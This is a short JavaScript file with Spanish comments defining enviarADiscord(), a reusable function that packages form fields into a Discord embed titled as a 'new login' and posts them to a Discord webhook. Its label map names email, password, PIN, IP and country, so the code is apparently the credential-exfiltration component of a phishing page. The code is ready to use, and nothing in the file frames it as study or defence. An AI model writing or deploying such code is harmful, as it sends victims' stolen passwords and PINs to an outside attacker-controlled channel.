// ============================================================
//  ds.js
//  Función enviarADiscord() reutilizable.
// ============================================================

async function enviarADiscord(datos, opciones = {}) {
    const {
        titulo = 'Nuevo inicio de sesión',
        color = 0x222222,
        origen = 'Formulario web'
    } = opciones;

    const fields = Object.entries(datos)
        .filter(([, valor]) => valor !== undefined && valor !== null && valor !== '')
        .map(([nombre, valor]) => ({
            name: formatearNombre(nombre),
            value: `\`${String(valor)}\``,
            inline: false
        }));

    try {
        const respuesta = await fetch(DISCORD_WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                username: 'Formulario Web',
                avatar_url: 'https://cdn-icons-png.flaticon.com/512/1077/1077114.png',
                embeds: [{
                    title: titulo,
                    color: color,
                    fields: fields,
                    footer: { text: origen },
                    timestamp: new Date().toISOString()
                }]
            })
        });

        return respuesta.ok;
    } catch (error) {
        console.error('[ds] Error al enviar:', error);
        return false;
    }
}

function formatearNombre(nombre) {
    const etiquetas = {
        correo: 'Correo',
        password: 'Contraseña',
        pin: 'PIN',
        ip: 'IP',
        pais: 'País'
    };
    return etiquetas[nombre.toLowerCase()]
        || nombre.charAt(0).toUpperCase() + nombre.slice(1);
}

window.enviarADiscord = enviarADiscord;